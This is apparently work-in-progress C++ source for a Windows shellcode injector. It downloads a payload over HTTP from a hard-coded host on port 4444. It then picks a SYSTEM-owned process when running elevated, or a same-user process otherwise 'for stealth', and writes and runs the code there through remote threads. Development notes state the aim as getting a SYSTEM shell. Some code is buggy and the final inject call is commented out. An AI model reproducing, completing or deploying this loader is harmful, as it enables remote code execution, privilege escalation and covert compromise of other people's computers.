#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <vector>
#include <tlhelp32.h>
#include  <securitybaseapi.h>
#include <wininet.h>



const char* HOST ="192.168.178.71"; // configurable (for demonstration)
const INTERNET_PORT PORT= 4444; // configurable     (for demonstration)
 

bool isSystemProc(char* name){
const static char* ignoreList[] = {
  "smss.exe",
  "csrss.exe",
  "wininit.exe",
  "services.exe",
  "lsass.exe",
  "winlogon.exe",
  "svchost.exe", 
  "spoolsv.exe",  
  "LogonUI.exe", 
  "sihost.exe",
  "fontdrvhost.exe",
  "Memory Compression",
  "Secure System",
  "Registry"
 };
size_t blacklist_len=sizeof(ignoreList)/sizeof(ignoreList[0]);
for (size_t i=0;i<blacklist_len;i++)
    if(!strcmp(ignoreList[i],name))
     return true;
return false;
}

std::vector<DWORD> ScanProcesses(){
DWORD SELF=GetCurrentProcessId();
std::vector<DWORD> PIDS;
HANDLE SnapHandle = CreateToolhelp32Snapshot(0x00000002,0);
PROCESSENTRY32 P_Config;
P_Config.dwSize = sizeof(PROCESSENTRY32);
Process32First(SnapHandle,&P_Config);
while (1) {
if(P_Config.th32ProcessID>4 && P_Config.th32ProcessID!=SELF && !isSystemProc(P_Config.szExeFile))
PIDS.push_back(P_Config.th32ProcessID);
Process32Next(SnapHandle,&P_Config);
DWORD ERR=GetLastError();
if(ERR==ERROR_NO_MORE_FILES){
    CloseHandle(SnapHandle);
    return PIDS;
}
}
}


bool isElevated(HANDLE LOCAL_PHANDLE){  
   PHANDLE HTOK;
   OpenProcessToken(LOCAL_PHANDLE,TOKEN_READ,HTOK);
   TOKEN_ELEVATION TOK_ELEV; 
   DWORD TOK_ELEV_SIZE=sizeof(TOKEN_ELEVATION);
   GetTokenInformation(*HTOK,TokenElevation,NULL,0,&TOK_ELEV_SIZE);
   GetTokenInformation(*HTOK,TokenElevation,&TOK_ELEV,TOK_ELEV_SIZE,&TOK_ELEV_SIZE);
   if(TOK_ELEV.TokenIsElevated)
    return true;
    return false;
 }



SID* GetSID(HANDLE token){
    // fix hier
    DWORD required_size;
    GetTokenInformation(token,TokenUser,NULL,0,&required_size);
    TOKEN_USER* tok_usr=(TOKEN_USER*)malloc(required_size);
    GetTokenInformation(token,TokenUser,tok_usr,required_size,&required_size);
    return (SID*)tok_usr->User.Sid;
}

bool isSameSID(HANDLE LOCAL_PHANDLE,SID* SELF_SID){
    HANDLE HTOK;
    OpenProcessToken(LOCAL_PHANDLE,TOKEN_READ,&HTOK);
    SID* PROC_SID=(SID*)GetSID(HTOK);
    if(EqualSid(SELF_SID,PROC_SID))
        return true;
    
    return false; 

}


DWORD GetIntegrity(HANDLE handle,bool ishtok){
    HANDLE htok;
    if(ishtok)
        htok=handle;
    else
        OpenProcessToken(handle,TOKEN_READ,&htok);
    
    DWORD size;
    GetTokenInformation(htok,TokenIntegrityLevel,NULL,0,&size);

    TOKEN_MANDATORY_LABEL* tok_integrity=(TOKEN_MANDATORY_LABEL*)malloc(size);

    GetTokenInformation(htok,TokenIntegrityLevel,tok_integrity,size,&size);
    
    DWORD* count=(DWORD*)GetSidSubAuthorityCount(tok_integrity->Label.Sid);
    
    DWORD integrity=*GetSidSubAuthority(tok_integrity->Label.Sid,*count);
    return integrity;
  
}

HANDLE SelfLevelProc(const std::vector<DWORD> &PIDS, SID* SELF_SID,DWORD SELF_INTEGRITY){
 for(const DWORD pid:PIDS){
    HANDLE proc=OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION,FALSE,pid);
    if(!proc)   
     continue; 
// check if same SID  and same integrity level
 if(isSameSID(proc,SELF_SID) && SELF_INTEGRITY>=GetIntegrity(proc,false))
    return proc;
 CloseHandle(proc);   
    }
return NULL;
}



HANDLE NT_AUTHORITY_Proc(const std::vector<DWORD> &PIDS){
for(const DWORD pid:PIDS){
     HANDLE proc=OpenProcess(PROCESS_ALL_ACCESS,FALSE,pid);
     if(!proc)
     continue;
     HANDLE htok;
     OpenProcessToken(proc,TOKEN_READ,&htok);
     SID* proc_user_SID=GetSID(htok); // process user sid
     SID* NT_AUTHORITY_SID=(SID*)malloc(SECURITY_MAX_SID_SIZE);
     DWORD available_sz;
     if(!CreateWellKnownSid(WinNtAuthoritySid,NULL,NT_AUTHORITY_SID,&available_sz))
     return NULL;
     // check for process ran with NT/AUTHORITY SID
     if(EqualSid(proc_user_SID,NT_AUTHORITY_SID))
      return proc;
     CloseHandle(proc);
}
return NULL;
}

void enablePrivilege(HANDLE tok,const char* privilege){
TOKEN_PRIVILEGES tp;
LUID luid;
LookupPrivilegeValueA(NULL,privilege,&luid);
tp.Privileges[0].Luid=luid;
tp.Privileges[0].Attributes=SE_PRIVILEGE_ENABLED;
AdjustTokenPrivileges(tok,FALSE,&tp,0,NULL,NULL);
}

void fetchcode(LPCSTR HOST,INTERNET_PORT PORT,void* buff,DWORD* buff_size){
    HANDLE hInternet=InternetOpenA("Mozila/5.0",INTERNET_OPEN_TYPE_PRECONFIG,NULL,NULL,0); // L1-CONFIG-SETUP
    HINTERNET session=InternetConnectA(hInternet,HOST,PORT,NULL,NULL,INTERNET_SERVICE_HTTP,0,0); // L2-TCP-CONN-PREP
    DWORD dwFlags=INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_NO_AUTH | INTERNET_FLAG_RELOAD;
    // FIX HIERR ------
    HINTERNET hHttpReq=HttpOpenRequestA(session,NULL,"shellcode",NULL,NULL,NULL,dwFlags,0); // L3-HTTP-DATA
    
    BOOL isSent=HttpSendRequestA(hHttpReq,NULL,0,NULL,0);
    unsigned short req_counter=1;
    while(!isSent){ // HTTP-REQ
        isSent=HttpSendRequestA(hHttpReq,NULL,0,NULL,0);
        if(req_counter==5)
         exit(0);
        ++req_counter; 
    } 
    DWORD TOTAL_RECVD=0;
    DWORD RECVD=0;
    while(!InternetReadFile(hHttpReq,(LPVOID)buff,BUFSIZ,&RECVD) && RECVD>0){
        TOTAL_RECVD+=RECVD;
    }
    void* tmp=(void*)realloc((void*)buff,(size_t)TOTAL_RECVD);
    if(tmp!=NULL){
        buff=tmp;
        tmp=NULL;
    }
    *buff_size=TOTAL_RECVD;
    printf("SHELLCODE LOADED FROM NETWORK\n");
    InternetCloseHandle(hInternet); 
    InternetCloseHandle(session); 
    InternetCloseHandle(hHttpReq); 
   
}


void inject(HANDLE target,void* code,DWORD code_size){
// improve 
  void* addr=(void*)VirtualAllocEx(target,NULL,(SIZE_T)code_size,MEM_RESERVE|MEM_COMMIT,0X40);
  SIZE_T injected_sz;
  WriteProcessMemory(target,(LPVOID)addr,(LPCVOID)code,(SIZE_T)code_size,&injected_sz);
  HANDLE tHandle=CreateRemoteThread(target,NULL,0,(LPTHREAD_START_ROUTINE)addr,NULL,0,NULL);
  WaitForSingleObject(tHandle,INFINITE);
  CloseHandle(tHandle);
}


char* getProcessName(HANDLE &handle){
    DWORD NAME_SZ=200;
    char* NAME=(char*)malloc(NAME_SZ);
    QueryFullProcessImageNameA(handle,0,(LPSTR)NAME,&NAME_SZ);
    return NAME;
    
}


   
int main(int argc,char* argv[]){
    printf("APP IS RUNNING\n");
   HANDLE SELF_TOKEN=GetCurrentProcessToken();
   SID* SELF_SID=(SID*)GetSID(SELF_TOKEN);
   DWORD SELF_INTEGRITY=GetIntegrity(SELF_TOKEN,true);
   std::vector<DWORD>pids=ScanProcesses();
   void* buff=malloc(BUFSIZ); // shellcode buffer 
   DWORD BUFF_SZ; // shellcode size
   fetchcode(HOST,PORT,buff,&BUFF_SZ);
   HANDLE proc;
 
    if(isElevated(GetCurrentProcess())){
    printf("SELF PROCESS RUNNING AS ADMINSITRATOR\n");
    enablePrivilege(SELF_TOKEN,"SeDebugPrivilege");
    printf("PRIVILEGE ENABLED\n");
    proc=NT_AUTHORITY_Proc(pids); 
    printf("NT/AUTHORITY SYSTEM process retrieved\n"); 
    }
   else{
    printf("PROCESS IS NOT RUNNING AS ADMINISTRATOR\n");
    proc=SelfLevelProc(pids,SELF_SID,SELF_INTEGRITY);
    printf("SAME OR LOWER INTEGRITY PROCESS WITH SAME USER SID RETRIEVED\n");
   }

  // inject()
   CloseHandle(proc);
   free(buff); 
   return 0;
}


// ---------------------------------------------------- NOTES DURING DEVELOPMENT ---------------------------------------------------------------


// for linker to create IAT for OS loader. lib contains data about function --> .dll mapping.

// OS loader parses PE. compiler generrates PE. OS loader creates process from PE. 

// EXECUTABLE FORMAT + SYSCALLS + ISA (main reasons for platform specific Programs)


 // elevaated token of process is just token with additional privileges(due to integrity level). run-as administrator grant elevated privs to process main thread
    // aim is to get shell as System.
    // if self has elevated token than writing to system level process and get system level shell. (first enable seDebugPrivilege )

    // if not elevated than write to same SID and same INTEGRITY process memory . (for stealth)
    
    // from this process context.

        // self process is elevated; // running as administrator. can  write to any process memory.
    // enable seDebugPrivilege  
    // write to NT/AUTHORITY process . write function that filters for processes under NT/AUTHORITY
   
// on linux limited privileged user is created to run limited privileged processes. 
// on windows, due to integrity level concept, regular user can run process with low integrity level.
